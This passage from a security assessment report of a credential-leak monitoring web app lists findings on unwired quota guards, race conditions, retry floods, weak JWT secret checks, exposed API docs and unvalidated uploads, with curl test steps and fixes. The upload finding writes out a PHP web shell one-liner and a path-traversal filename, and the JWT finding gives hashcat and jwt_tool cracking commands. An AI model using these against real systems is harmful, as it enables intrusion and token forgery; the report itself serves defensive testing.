  3. Confirm the UI permits the same invalid value (no client-side block):
       open /sources, Edit bad-cron, set Schedule to "not a cron", click Save.
     Expected (vulnerable): "Saved" — the "Invalid cron expression" preview does not block.
  4. Confirm no frequency floor exists:
       curl -sS -X PATCH http://localhost:8000/api/v1/sources/$SRC_ID \
         -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
         -d '{"cron_expr":"* * * * *","queue":"heavy"}' -i | head -1
     Expected (vulnerable): HTTP 200.
  5. Observe the amplification:
       docker compose logs -f scheduler | grep -c "Enqueued source=bad-cron"
     Expected (vulnerable): one enqueue per 60-second tick.
       curl -sS "http://localhost:8000/api/v1/runs?source_id=$SRC_ID&limit=200" \
         -H "Authorization: Bearer $ADMIN_TOKEN" | jq '.total'
     Expected (vulnerable): total climbs roughly one per minute.
  ```

---

##### Quota guard and 429/403 circuit breaker are dead code; `quota_alerts` can never fire — Business Logic

- **Source scan**: Business logic scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/enrichers/quota.py:1-42`; `backend/app/enrichers/hibp.py:19-40`; `backend/app/pipeline/runner.py:191-195`; `backend/app/api/routers.py:106-120`; `backend/app/workers/tasks.py:62-80` — `GET /api/v1/overview/stats` (`quota_alerts`), `POST /api/v1/sources/{id}/run`, ARQ job `run_source_job`
- **Severity rationale**: Medium. A documented security control (AGENTS.md §3: "metered OSINT enrichers stay quota-gated with `429`/`403` circuit breakers") does not exist in the running system, and the Overview dashboard displays an indicator that gives operators false assurance. Data-quality impact: `hibp_pwned_count` is populated as `NULL` rather than `0` on rate limiting, so analysts cannot distinguish "not found in HIBP" from "enrichment never ran", and the field is unreliable in ECS/OCSF SIEM events.
- **Business Rule Violated**: AGENTS.md §3: "metered OSINT enrichers stay quota-gated with `429`/`403` circuit breakers." The Overview dashboard's quota-alert indicator must reflect real enrichment-quota state.
- **Issue**: `QuotaGuard` is a fully implemented class with `consume()` and `trip_circuit()`, but a repository-wide search shows it is imported only by `backend/tests/unit/test_enrichers.py`. No production module constructs it. Consequently:
  - Nothing ever writes `sources.quota_state` — it is initialised to `{}` at creation (`pipeline_routers.py:196`, `cli.py:143,184`) and never mutated.
  - `PipelineRunner` constructs `HibpRangeEnricher()` with no quota wrapper and calls `await self._hibp.lookup_password(obs.password)` once per leaked password, inside the INGEST loop, with no throttling, no concurrency limit, no circuit breaker, and no quota.
  - A 429 or 403 from HIBP raises inside `lookup_password` via `resp.raise_for_status()`; `PipelineRunner` catches it broadly (`except Exception: hibp_count = None`) and silently continues, so rate limiting is invisible and the enrichment is silently lost rather than retried.
  - `GET /overview/stats` computes `quota_alerts` by reading `src.quota_state["circuit_open_until"]` for every enabled source. Since that key is never written, the counter is structurally always 0.
- **Impact**: The Overview dashboard displays a "quota alerts" indicator that can never fire, giving operators false assurance that enrichment quota is healthy. Meanwhile a large Telegram or Secretline dump containing N leaked plaintext passwords produces N sequential outbound HTTPS requests to `api.pwnedpasswords.com` with no rate control — for a 100k-credential dump that is 100k requests, which will trip HIBP's rate limiting. When it does, every subsequent lookup silently returns `None`, so `hibp_pwned_count` is populated as `NULL` rather than 0, and the findings are stored with no indication that enrichment failed.
- **Proof**:
  ```python
  # backend/app/enrichers/quota.py:9-42 — fully implemented, never instantiated in prod
  class QuotaGuard:
      """DB-backed quota tracker and HTTP 429/403 circuit breaker mutating `source.quota_state`."""
      def __init__(self, state: dict[str, Any]) -> None:
          self._state = state
      def consume(self, count: int = 1, now: datetime | None = None) -> None: ...
      def trip_circuit(self, status_code: int, now: datetime | None = None, cooldown_minutes: int = 60) -> None: ...
  ```
  Repository-wide search for `QuotaGuard|QuotaCircuitOpenError|trip_circuit` returns only `backend/app/enrichers/quota.py` (definition) and `backend/tests/unit/test_enrichers.py` (tests). No `quota_state` write exists anywhere in `backend/app`.
  ```python
  # backend/app/pipeline/runner.py:191-195 — unguarded per-credential call, silent failure
  hibp_count: int | None = None
  if pw_stat == PasswordStatus.LEAKED:
      try:
          hibp_count = await self._hibp.lookup_password(obs.password)   # no quota, no throttle
      except Exception:
          hibp_count = None                                            # 429 swallowed silently
  ```
  ```python
  # backend/app/enrichers/hibp.py:27-32 — rate-limit response raises, then is swallowed
  if self._client is not None:
      resp = await self._client.get(url, headers=headers, timeout=15.0)
  else:
      async with httpx.AsyncClient(timeout=15.0) as client:
          resp = await client.get(url, headers=headers)
  resp.raise_for_status()          # 429/403 -> exception -> caught above -> None
  ```
  ```python
  # backend/app/api/routers.py:109-120 — reads a key that is never written
  quota_alerts = 0
  for src in enabled_sources:
      raw_until = (src.quota_state or {}).get("circuit_open_until")   # always absent
      if raw_until:
          ...
          if until > now:
              quota_alerts += 1
  ```
  ```python
  # backend/app/workers/tasks.py:79 and backend/app/api/pipeline_routers.py:165 — no guard wired
  hibp=HibpRangeEnricher(),
  ```
- **Remediation**: Wire `QuotaGuard` into the pipeline: construct it from `source.quota_state` in `PipelineRunner` (or a thin `EnricherService`), call `consume(1)` before each `lookup_password`, call `trip_circuit(resp.status_code)` on 429/403, and persist the mutated `quota_state` back to the source in the same transaction as the ingest. Add a configurable daily `limit` per source and a cooldown. Distinguish "not found" (`0`) from "not attempted" (`None`) in `hibp_pwned_count`, and record an enrichment-failure metric on the `RunStage` so silent 429s are visible. Add an integration test asserting that a 429 from a stubbed HIBP endpoint sets `circuit_open_until` and that `/overview/stats` then reports `quota_alerts >= 1`. Consider batching or caching by SHA-1 prefix to reduce request volume.
- **Dynamic Test**:
  ```
  1. Confirm no production code path writes quota_state:
       docker compose exec postgres psql -U dwmon -d dwmon \
         -c "SELECT name, quota_state FROM sources;"
     Expected (vulnerable): every row is {} — the column is never populated.
  2. Confirm the dashboard counter is structurally zero:
       curl -sS http://localhost:8000/api/v1/overview/stats -H "Authorization: Bearer $ANALYST_TOKEN" \
         | jq .quota_alerts
     Expected (vulnerable): 0, regardless of enrichment activity.
  3. Confirm there is no request throttling. Ingest a ULP file with many leaked passwords
     and count outbound HIBP calls (e.g. via a proxy or by timing):
       python3 -c "
       for i in range(200):
           print(f'https://identity.example.com:user{i}@example.com:ValidPass{i}!')
       " > /tmp/many.txt
       curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
         -H "Authorization: Bearer $ANALYST_TOKEN" -F "file=@/tmp/many.txt" \
         -w '\n%{time_total}\n' -o /dev/null
     Expected (vulnerable): 200 sequential HTTPS requests with no delay and no cap;
     the run takes minutes and no quota_state is written afterwards.
  4. Confirm rate-limit responses are silently swallowed. Point the enricher at a stub
     returning 429 (or observe a real 429 from HIBP under load), then inspect:
       curl -sS "http://localhost:8000/api/v1/findings?limit=5" -H "Authorization: Bearer $ANALYST_TOKEN" \
         | jq '.items[] | {username, hibp_pwned_count}'
     Expected (vulnerable): hibp_pwned_count is null — indistinguishable from "not attempted".
  5. Confirm no circuit breaker opens:
       docker compose exec postgres psql -U dwmon -d dwmon \
         -c "SELECT name, quota_state FROM sources;"
       curl -sS http://localhost:8000/api/v1/overview/stats -H "Authorization: Bearer $ANALYST_TOKEN" \
         | jq .quota_alerts
     Expected (vulnerable): quota_state still {}, quota_alerts still 0.
  6. Control: run the unit tests to show QuotaGuard itself works in isolation:
       cd backend && uv run pytest tests/unit/test_enrichers.py -q
     Expected: passes — proving the class is correct but unwired.
  ```

---

##### No concurrency guard on runs of the same source — Business Logic ⚠ Likely Vulnerable

- **Source scan**: Business logic scan
- **Classification**: Likely Vulnerable
- **Endpoint / File**: `backend/app/api/pipeline_routers.py:229-262`; `backend/app/pipeline/runner.py:82-103,180-183,197-214,253-256`; `backend/app/workers/tasks.py:58-83`; `backend/app/repositories/sqlalchemy.py:92-94,125-128,142-144` — `POST /api/v1/sources/{source_id}/run`, `POST /api/v1/sources/{source_id}/test`, ARQ job `run_source_job`
- **Severity rationale**: Medium. The database unique indexes prevent silent duplicate findings, so this is not clean data corruption — but they convert the race into a hard failure (`IntegrityError` → HTTP 500 → whole transaction rolled back → checkpoint not advanced), which chains with the retry-forever behaviour (finding #29) into a persistent failure loop. The lost updates on `finding_count` and the checkpoint are genuinely silent. Exploitation requires only two overlapping requests.
- **Business Rule Violated**: At most one pipeline run per source may be in flight at a time. Checkpoint advancement, account counters, and duplicate suppression must be atomic with respect to concurrent runs.
- **Issue**: There is no "is this source already running?" check in `run_source`, in the manual-run route, or in `run_source_job`. `POST /sources/{id}/run` executes the full pipeline synchronously inside the API process, so it can overlap a scheduled ARQ job, another manual run, or a dry run. Within a run, four shared-state operations are non-atomic read-modify-write sequences:
  1. **Checkpoint**: each run reads `source.checkpoint` at the start and writes `source.checkpoint = col_res.updated_checkpoint` at the end — last writer wins, so a concurrent run's `seen`/`seen_ids` progress is silently discarded.
  2. **Dedupe**: `if dedupe_key in seen_keys or (await self._findings.get_by_dedupe_key(dedupe_key)) is not None` is a check-then-insert with no `SELECT ... FOR UPDATE` and no `ON CONFLICT DO NOTHING`. The `dedupe_key` unique index is the only backstop, and violating it raises `IntegrityError`.
  3. **Account upsert**: `get_by_username_lower` then `upsert` is a check-then-insert against the `accounts.username_lower` unique index — the same TOCTOU shape.
  4. **Account counters**: `acc.finding_count += 1` is a Python-level increment on a loaded ORM object, so two concurrent runs both read N and both write N+1, losing a count.
- **Impact**: The database unique indexes do prevent silent duplicate findings, so this is not a clean data-corruption bug — but they convert the race into a hard failure. `IntegrityError` is not caught anywhere in `run_source` (only `LookupError` is handled by the routes), so the whole transaction rolls back: every finding already ingested in that run is lost, the run row disappears, the checkpoint does not advance, and the route returns HTTP 500. This chains with the retry behaviour in finding #29 to produce a persistent failure loop under concurrent load. The lost-update on `finding_count` and on the checkpoint is genuinely silent. Exploitation requires only two overlapping requests, which is trivial with `curl --parallel` or a double-clicked "Run" button — and the "Run" button in `SourcesPage` has no in-flight guard, so a double-click reproduces it.
- **Proof**:
  ```python
  # backend/app/pipeline/runner.py:82-103 — no in-flight check, checkpoint read once
  async def run_source(self, source_id, trigger="manual", dry_run=False, config_override=None):
      source = await self._sources.get_by_id(source_id)
      if source is None:
          raise LookupError(f"Source {source_id} not found")
      run = await self._runs.create_run(PipelineRun(source_id=source.id, trigger=trigger,
                                                   status=RunStatus.RUNNING.value, metrics={}))
      ...
      plugin = self._registry.get(source.kind)
      col_res = await plugin.collect(cfg, dict(source.checkpoint), dry_run=dry_run)  # stale read
  ```
  ```python
  # backend/app/pipeline/runner.py:180-183 — check-then-insert, no locking
  if dedupe_key in seen_keys or (await self._findings.get_by_dedupe_key(dedupe_key)) is not None:
      dupes += 1
      continue
  seen_keys.add(dedupe_key)
  ```
  ```python
  # backend/app/pipeline/runner.py:197-214 — check-then-insert + non-atomic counter
  acc = await self._accounts.get_by_username_lower(uname_lower)
  if acc is None:
      acc = Account(..., finding_count=0, ...)
      await self._accounts.upsert(acc)      # races on accounts.username_lower unique index
  acc.finding_count += 1                   # lost update under concurrency
  ```
  ```python
  # backend/app/pipeline/runner.py:253-256 — last-writer-wins checkpoint
  if not dry_run and col_res.updated_checkpoint is not None:
      source.checkpoint = col_res.updated_checkpoint
      source.updated_at = now
      await self._sources.save(source)
  ```
  ```python
  # backend/app/api/pipeline_routers.py:247-262 — only LookupError is handled
  try:
      run = await runner.run_source(source_id, trigger="manual", dry_run=False)
      await session.commit()
  except LookupError as exc:
      raise HTTPException(status_code=404, detail=str(exc)) from exc
  # IntegrityError / DataError propagate as HTTP 500 and roll back everything
  ```
- **Remediation**: Add a per-source advisory lock or a `SELECT ... FOR UPDATE` on the `sources` row at the start of `run_source` (or a `pipeline_runs` partial unique index on `(source_id) WHERE status = 'running'`), and return 409 Conflict if the source is busy. Replace the dedupe check-then-insert with `INSERT ... ON CONFLICT (dedupe_key) DO NOTHING` and inspect the row count. Replace `acc.finding_count += 1` with `UPDATE accounts SET finding_count = finding_count + 1 WHERE id = :id`, or derive the counter at read time. Wrap each stage in its own `try/except` so a single `IntegrityError` or `DataError` does not discard the whole run (finding #14). Add an in-flight guard to the frontend "Run" and "Dry run" buttons.
- **Dynamic Test**:
  ```
  1. Pick a source that will ingest at least one new finding (or seed one via upload).
     Note its current checkpoint:
       curl -sS http://localhost:8000/api/v1/sources -H "Authorization: Bearer $ADMIN_TOKEN" \
         | jq '.[] | select(.name=="probe") | .checkpoint'
  2. Fire two manual runs concurrently:
       curl -sS -X POST http://localhost:8000/api/v1/sources/$SRC_ID/run \
         -H "Authorization: Bearer $ADMIN_TOKEN" -o /tmp/run1.json -w '%{http_code}\n' &
       curl -sS -X POST http://localhost:8000/api/v1/sources/$SRC_ID/run \
         -H "Authorization: Bearer $ADMIN_TOKEN" -o /tmp/run2.json -w '%{http_code}\n' &
       wait
     Expected (vulnerable): both requests are accepted (no 409); one may return 500
     with an IntegrityError traceback in `docker compose logs api`.
  3. Confirm the loser lost its entire transaction:
       curl -sS "http://localhost:8000/api/v1/runs?source_id=$SRC_ID&limit=10" \
         -H "Authorization: Bearer $ADMIN_TOKEN" | jq '.total'
     Expected (vulnerable): fewer run rows than successful HTTP responses, or a run
     whose metrics.new_rows is 0 despite the collector having fetched observations.
  4. Confirm the checkpoint lost an update (compare against step 1):
       curl -sS http://localhost:8000/api/v1/sources -H "Authorization: Bearer $ADMIN_TOKEN" \
         | jq '.[] | select(.name=="probe") | .checkpoint'
     Expected (vulnerable): the union of both runs' seen/seen_ids is not present —
     one run's progress was discarded.
  5. Confirm the account counter drifted. Ingest the same username via two concurrent
     uploads and compare finding_count to the number of findings actually listed:
       for i in 1 2; do curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
         -H "Authorization: Bearer $ANALYST_TOKEN" -F "file=@/tmp/ulp-$i.txt" & done; wait
       curl -sS http://localhost:8000/api/v1/accounts/$ACC_ID -H "Authorization: Bearer $ANALYST_TOKEN" \
         | jq '{count: .account.finding_count, listed: (.findings | length)}'
     Expected (vulnerable): count != listed (lost update), or a 500 from the unique-index race.
  6. Control: repeat step 2 sequentially and confirm both succeed with no 500 —
     proving the failure is concurrency-specific.
  ```

---

##### Permanently failing sources retry forever with no backoff and flood notifications — Business Logic ⚠ Likely Vulnerable

- **Source scan**: Business logic scan
- **Classification**: Likely Vulnerable
- **Endpoint / File**: `backend/app/workers/scheduler.py:18-40,65-89`; `backend/app/pipeline/runner.py:130-145,253-256`; `backend/app/services/notification_service.py:16-32`; `backend/app/repositories/sqlalchemy.py:313-341`; `backend/app/workers/tasks.py:101-118` — scheduler process `app.workers.scheduler`; `GET /api/v1/notifications`; `GET /api/v1/runs`
- **Severity rationale**: Medium. A permanently failing source produces ~24 failed runs and ~24 error notifications per day per source, indefinitely — a slow but certain notification-table and runs-table growth that degrades the compact paginated Notifications view the analysts rely on, and risks burying genuine P1 alerts. A slow-failing source additionally occupies a worker slot for up to six hours per attempt, starving legitimate work. Rated Likely rather than confirmed because the exact retry cadence depends on ARQ's `keep_result` configuration and on the source's `catch_up` setting, neither of which is pinned in `FastWorkerSettings`/`HeavyWorkerSettings`; the qualitative defect (no backoff, no breaker, no dedup) is unambiguous in the code.
- **Business Rule Violated**: Repeated collection failures must back off, trip a circuit breaker, or disable the source. A failing source must not generate unbounded operator noise.
- **Issue**: `source.checkpoint` advances only on a successful non-dry-run ingest, and `is_source_due` returns `True` whenever `checkpoint["last_run"]` is absent or unparseable. A source that always fails — revoked Telegram session, deleted target page, wrong CSS selector, expired Secretline cookie, unreachable mirror — therefore stays permanently "due". The only dampening is ARQ's `_job_id` de-duplication, which expires after `keep_result` (3600 s by default), so a permanently failing source is retried roughly hourly forever. There is no attempt counter, no exponential backoff, no maximum-failure threshold, no auto-disable, and no `quota_state` circuit breaker (finding #27). Each attempt writes one `pipeline_runs` row, four `run_stages` rows, and one `Notification` via `NotificationService.notify`, which has no de-duplication or rate limiting.
- **Impact**: The behaviour is deterministic and unbounded, but the practical severity depends on the failure mode. A source that fails fast (a 404 from `web_bs4`, a missing `tg.session`) produces ~24 failed runs and ~24 error notifications per day per source, indefinitely — a slow but certain notification-table and runs-table growth that degrades the compact paginated Notifications view the analysts rely on, and risks burying genuine P1 alerts. A source that fails slowly (a Telegram download that times out at `job_timeout`) additionally occupies a worker slot for up to six hours per attempt, starving legitimate work.
- **Proof**:
  ```python
  # backend/app/workers/scheduler.py:25-31 — a failing source never advances, so stays due
  last_raw = checkpoint.get("last_run")
  if not last_raw:
      return True
  try:
      last_dt = datetime.strptime(str(last_raw)[:19], "%Y-%m-%d %H:%M:%S").replace(tzinfo=UTC)
  except ValueError:
      return True                                 # unparseable => always due
  ```
  ```python
  # backend/app/pipeline/runner.py:130-145 — failure path never advances the checkpoint
  except Exception as exc:
      await self._finish_stage(fetch_stage, StageStatus.FAILED, {}, f"{type(exc).__name__}: {exc}")
      ...
      run.status = RunStatus.FAILED.value
      run.finished_at = datetime.now(UTC)
      run.error_summary = f"fetch failed: {exc}"
      await self._notifications.notify(          # one notification per attempt, no dedup
          level="error", title=f"Source {source.name} fetch failed",
          body=str(exc), run_id=run.id,
      )
      await self._session.flush()
      return run                                 # checkpoint untouched
  ```
  ```python
  # backend/app/pipeline/runner.py:253-256 — checkpoint only advances on success
  if not dry_run and col_res.updated_checkpoint is not None:
      source.checkpoint = col_res.updated_checkpoint
  ```
  ```python
  # backend/app/services/notification_service.py:16-32 — no dedup key, no rate limit
  async def notify(self, level, title, body, run_id=None, finding_id=None) -> Notification:
      row = Notification(level=level, title=title, body=body, run_id=run_id,
                         finding_id=finding_id, read=False)
      return await self._repo.add(row)
  ```
  `FastWorkerSettings` / `HeavyWorkerSettings` in `backend/app/workers/tasks.py:101-118` set `job_timeout` but no `keep_result`, no `max_tries`, and no retry policy.
- **Remediation**: Track consecutive failures per source (e.g. `source.quota_state["consecutive_failures"]` or a dedicated column) and apply exponential backoff in `is_source_due`; auto-disable the source after N consecutive failures and emit a single notification. Set ARQ `max_tries` and an explicit `keep_result` on the worker settings. De-duplicate `NotificationService.notify` on a `(level, title, source_id)` key within a cooldown window, or collapse repeated failures into a single rolling notification with a counter. Additionally, distinguish "no new data" (a successful empty run) from "failure" so a healthy but quiet source still advances `last_run`.
- **Dynamic Test**:
  ```
  1. Create a source that will always fail (unreachable base_url):
       curl -sS -X POST http://localhost:8000/api/v1/sources \
         -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
         -d '{"name":"always-fails","kind":"web_bs4","queue":"fast","enabled":true,\
              "cron_expr":"*/5 * * * *","catch_up":true,\
              "config":{"base_url":"http://127.0.0.1:1/nope","item_selector":".x"}}'
  2. Record the notification baseline:
       curl -sS http://localhost:8000/api/v1/notifications -H "Authorization: Bearer $ANALYST_TOKEN" | jq '.total'
  3. Wait 2-3 hours, then re-count:
       curl -sS "http://localhost:8000/api/v1/notifications?unread_only=true&limit=200" \
         -H "Authorization: Bearer $ANALYST_TOKEN" \
         | jq '[.items[] | select(.title | test("always-fails"))] | length'
     Expected (vulnerable): a growing count with no plateau and no auto-disable.
  4. Confirm the source is still enabled and still being enqueued:
       curl -sS http://localhost:8000/api/v1/sources -H "Authorization: Bearer $ADMIN_TOKEN" \
         | jq '.[] | select(.name=="always-fails") | {enabled, checkpoint}'
       docker compose logs scheduler | grep -c "always-fails"
     Expected (vulnerable): enabled=true, checkpoint has no last_run, enqueue count keeps rising.
  5. Confirm no backoff: the interval between consecutive enqueues stays constant
     rather than growing:
       docker compose logs scheduler | grep "always-fails" | awk '{print $1,$2}' | tail -20
  6. Confirm genuine P1 alerts get buried — check how many pages of notifications
     the analyst must page through to reach a real P1 candidate.
  ```

---

#### Low

##### JWT signing secret validated by length only — weak operator-chosen secrets accepted — JWT ⚠ Likely Vulnerable

- **Source scan**: JWT scan
- **Classification**: Likely Vulnerable
- **Endpoint / File**: `backend/app/security/auth.py:41-46` — `JwtTokenProvider.__init__` (applies to both issuance and verification)
- **Severity rationale**: Low. Exploitability depends entirely on the secret an operator actually sets in `DWMON_JWT_SECRET`, which cannot be determined from source (and `.env` contents were out of assessment scope). The defect is the absence of enforcement, not a confirmed weak value — and finding #1 already covers the far more serious known-default case. It is retained because it is the control that would have caught finding #1.
- **Issue**:
  ```python
  def __init__(self, secret: str, expire_minutes: int = 480, algorithm: str = "HS256") -> None:
      if len(secret) < 16:
          raise ValueError("JWT secret must be at least 16 characters")
  ```
  The only strength control is a 16-character length floor. A 16-character dictionary phrase (`correcthorsebatt`, `dwmonprodsecret1`) passes silently. HS256 secrets are brute-forceable offline at high rates once any single token is captured, and tokens are trivially obtainable by any authenticated user (or from the browser `localStorage` / proxy logs). Note that the check does correctly prevent the empty/`""` case that `DWMON_ENCRYPTION_KEY` suffers from (finding #11), but it provides no meaningful entropy guarantee.
- **Impact**: If an operator configures a low-entropy secret, it is brute-forceable offline at high rates once any single token is captured, and tokens are trivially obtainable by any authenticated user (or from the browser `localStorage` / proxy logs). A recovered secret yields the same full token-forgery capability as finding #1. The check does correctly prevent the empty/`""` case that `DWMON_ENCRYPTION_KEY` suffers from (finding #11), but it provides no meaningful entropy guarantee.
- **Proof**:
  ```
  backend/app/security/auth.py:41-46   def __init__(self, secret, expire_minutes=480, algorithm="HS256"):
                                         if len(secret) < 16: raise ValueError("JWT secret must be at least 16 characters")
  ```
  A 16-character dictionary phrase (`correcthorsebatt`, `dwmonprodsecret1`) passes the only strength check silently.
- **Uncertainty**: Exploitability depends on the secret an operator actually sets; this cannot be determined from source. The defect is the absence of enforcement, not a confirmed weak value.
- **Remediation**: Raise the floor to at least 32 bytes and add an entropy/character-class check, or better, generate the secret with `secrets.token_hex(32)` in the bootstrap path and refuse to start if the configured secret matches a low-entropy pattern or a known placeholder (including the compose/config default and the `.env.example` value `change_me_random_hex_secret_at_least_32_bytes`). Document the `hashcat -m 16500` brute-force risk in the deployment guide.
- **Dynamic Test** (not executed — static assessment only):
  ```
  hashcat -a 0 -m 16500 captured.jwt rockyou.txt
  jwt_tool <token> -C -d rockyou.txt
  ```
- **Adjacent hardening note from the same scan**: the `algorithm` constructor parameter is caller-supplied (`auth.py:41`); no current caller passes anything other than the default `HS256` (`main.py:32`, `cli.py:44`, tests). Pinning it to a literal `"HS256"` — or asserting it is in an allowlist — would remove the risk of a future caller introducing an unsafe value. No `iss`/`aud` claims are issued or validated (`auth.py:50-56`); in a single-service deployment this is low impact, but it means any token signed with the same secret by another service is accepted.

---

##### FastAPI documentation and OpenAPI schema are unauthenticated and directly reachable on the host — Missing Auth ⚠ Likely Vulnerable

- **Source scan**: Authorization scan (also recorded as defense-in-depth observation D5 in XSS scan)
- **Classification**: Likely Vulnerable
- **Endpoint / File**: `GET /docs`, `GET /redoc`, `GET /openapi.json` — `backend/app/main.py:27,34-35`; `docker-compose.yml:46-47`; `frontend/nginx.conf:8-16`
- **Severity rationale**: Low. There is no sensitive data and no state change, so this is information disclosure rather than a missing-auth vulnerability on a sensitive action. It is retained because it materially shortens the attack path for findings #4 and #16 by mapping the privilege model and enumerating the exact admin-only routes, role enum values, API-key scope vocabulary, and the `SourceCreateRequest.config` structure.
- **Issue**: `create_app` constructs `FastAPI(title="dwmon API", version="0.2.0")` without `docs_url=None`, `redoc_url=None`, or `openapi_url=None`, and adds no dependency to the framework routes. The `api` container publishes `8000:8000` to the host, so these paths are reachable without traversing nginx — and nginx only proxies `/api/` in any case, so they are never behind the SPA.
- **Impact**: The generated schema enumerates every route, HTTP method, query parameter, request body model, and response model, including the exact admin-only paths (`/api/v1/users`, `/api/v1/settings`, `/api/v1/sources/{source_id}/run`), the role enum values (`admin`/`analyst`/`read_only`), the API-key scope vocabulary (`findings:reveal`, `findings:write`, `exports:read`, `admin`), the `FindingOut` field list showing which credential metadata is queryable, and the internal `SourceCreateRequest.config` structure that reveals collector configuration keys. This materially shortens the attack path for findings #4 and #16 and maps the privilege model for an attacker attempting vertical escalation. Additionally, FastAPI's Swagger UI page loads its JavaScript bundle from a third-party CDN (`cdn.jsdelivr.net`), which is a supply-chain surface rather than an application XSS. `sast/architecture.md` classifies the framework documentation endpoints as "No application dependency" in the Entry Points table, i.e. a known public surface.
- **Proof**:
  ```python
  # backend/app/main.py:27-35
  app = FastAPI(title="dwmon API", version="0.2.0")   # docs_url/redoc_url/openapi_url left at defaults
  app.state.settings = cfg
  ...
  app.include_router(router)
  app.include_router(pipeline_router)
  # No app-level dependencies=[Depends(get_current_user)] and no auth middleware.
  ```
  ```yaml
  # docker-compose.yml:46-47
  ports:
    - "8000:8000"     # API reachable directly from the host, bypassing nginx
  ```
  ```nginx
  # frontend/nginx.conf:8-16 — only /api/ is proxied; /docs is not routed by nginx at all
  location /api/ { proxy_pass http://api:8000/api/; ... }
  ```
- **Remediation**: For a production deployment, either disable the framework docs (`FastAPI(..., docs_url=None, redoc_url=None, openapi_url=None)`) or gate them behind Admin auth, and stop publishing port `8000` to the host so the API is reachable only through the nginx `/api/` proxy (`ports:` → `expose: ["8000"]`). Note that `dwmon export-openapi` (`backend/app/cli.py:202-216`) already provides an offline schema export, so the runtime endpoint is not needed for the frontend codegen workflow (`npm run gen:api`).
- **Dynamic Test**:
  ```
  # No token supplied
  curl -s -o /dev/null -w '%{http_code}\n' http://localhost:8000/openapi.json
  curl -s -o /dev/null -w '%{http_code}\n' http://localhost:8000/docs
  curl -s -o /dev/null -w '%{http_code}\n' http://localhost:3000/docs
  # EXPECTED (secure): 404 on all three
  # OBSERVED (vulnerable): 200 on the first two, with the full route/role/scope map
  curl -s http://localhost:8000/openapi.json | jq '.paths | keys'
  ```

---

##### OathNet HTML / ULP manual upload endpoint accepts any file type with no validation — File Upload ⚠ Likely Vulnerable

- **Source scan**: File upload scan
- **Classification**: Likely Vulnerable
- **Endpoint / File**: `POST /api/v1/uploads/oathnet-html` — `backend/app/api/pipeline_routers.py:345-381`; downstream `backend/app/collectors/manual_upload.py:84-118` and `backend/app/services/retention_service.py:30-69`
- **Severity rationale**: Low. No RCE path is reachable: the stored file is Fernet-encrypted before being written, renamed with a server-generated SHA-256 prefix and a forced `.enc` suffix, placed outside any web root with dir mode `0700` / file mode `0600`, and never served, executed, or extracted. The residual risk from the missing validation is defense-in-depth plus two out-of-skill-class issues (unvalidated-filename persistence into `artifacts.filename` / `findings.raw_source_file` / run-log excerpts, and unbounded in-memory buffering).
- **Issue**: **No extension validation of any kind.** The handler accepts the multipart part, reads the whole body with `await file.read()`, and forwards `file.filename` verbatim as `config_override["filename"]`. There is no filename/extension allowlist, no `Content-Type` check, no magic-byte/content inspection, and no size cap. The client-side `accept=".html,.htm,text/html"` on `frontend/src/components/OathnetUploadModal.tsx` (line 43) is a browser hint only and is not enforced server-side. The collector's branch `if filename.lower().endswith(".html") or "data-stealer-results" in text` (`manual_upload.py` line 94) is a *parser selection* heuristic, not a security control — any non-`.html` file silently falls through to the ULP line parser.
- **Proof** (bypass vector): Upload any file type directly; no bypass is even required.
  ```
  curl -X POST https://dwmon.example.com/api/v1/uploads/oathnet-html \
    -H "Authorization: Bearer <analyst-or-admin-jwt>" \
    -F "file=@shell.php;type=text/html;filename=shell.php"
  ```
  An attacker can also supply an arbitrary/hostile `filename` (`../../../../etc/cron.d/pwn`, a 4 KB string, or HTML/JS markup) because it is taken from the multipart part header without validation.
- **Storage path**: `settings.artifact_dir` (`/var/lib/dwmon/artifacts`, host bind `./data/artifacts`). Written as `<sha256[:16]>_<sanitized_name>.enc` — **not** web-served, **not** in the nginx root (`/usr/share/nginx/html`), and no API endpoint ever reads artifacts back (`ArtifactRetentionService.read_retained` has no production caller). Files above `artifact_retention_max_mb` (default 50 MB, max 2048) are never persisted at all (`purged_at = now`).
- **Impact**: Residual risk from the missing validation is defense-in-depth and out-of-skill-class issues:
  - Unvalidated `filename` is persisted into `artifacts.filename` (String(512)) and `findings.raw_source_file` (String(512)) and echoed into `run_stages.log_excerpt` via `logs=[f"parsed {len(observations)} observations from {filename}"]` — an unvalidated-input-persistence / stored-XSS-and-log-injection surface (covered by the XSS skill, which found no exploitable XSS because all rendering is React text children).
  - `await file.read()` buffers the entire upload in memory with no `Content-Length`/size check, and the API is published directly on `8000:8000` in `docker-compose.yml` (bypassing the nginx default `client_max_body_size`), so unbounded memory consumption is possible (availability issue).
- **Mitigations already present (why this is not classified Vulnerable)**:
  1. Files stored outside the web root with no download/serve endpoint.
  2. Server-generated storage name (`<sha256[:16]>_<safe_name>.enc`) — extension is server-controlled, not user-controlled.
  3. Content encrypted at rest (Fernet) — ciphertext is not executable even if it were reachable.
  4. Filename sanitized before path construction: `Path(filename).name` strips directory components and `"".join(ch if ch.isalnum() or ch in "._-" else "_" ...)` neutralizes encoded separators (`%2e%2e%2f` → `.._2e_2e_2f`), so path traversal via the filename is blocked.
  5. Endpoint requires an authenticated Admin/Analyst (`require_roles(Role.ADMIN, Role.ANALYST, scope="findings:write")`) — not reachable by unauthenticated or read-only principals.
- **Remediation**:
  - Add a server-side allowlist: reject any upload whose `Path(filename).suffix.lower()` is not in `{".html", ".htm", ".txt"}` (the only formats `ManualUploadCollector` can meaningfully parse), and reject filenames longer than e.g. 255 bytes.
  - Add an explicit size cap before `await file.read()` (e.g. stream-read with a byte ceiling aligned to `artifact_retention_max_mb`) and set `client_max_body_size` in `frontend/nginx.conf` for the `/api/` location.
  - Normalize the filename before it is stored in `artifacts.filename` / `findings.raw_source_file` / run-log excerpts (e.g. reuse the same `safe_name` sanitizer already applied on the storage path).
  - Optionally add a content sanity check (decode as UTF-8 and reject binary/NUL-heavy payloads) as defense in depth.
- **Dynamic Test**:
  ```
  # Confirm arbitrary file types are accepted (expect HTTP 200 + a PipelineRunOut, not 400/415):
  printf '<?php system($_GET["c"]); ?>' > /tmp/shell.php
  curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
    -H "Authorization: Bearer $ANALYST_JWT" \
    -F "file=@/tmp/shell.php;type=text/html"

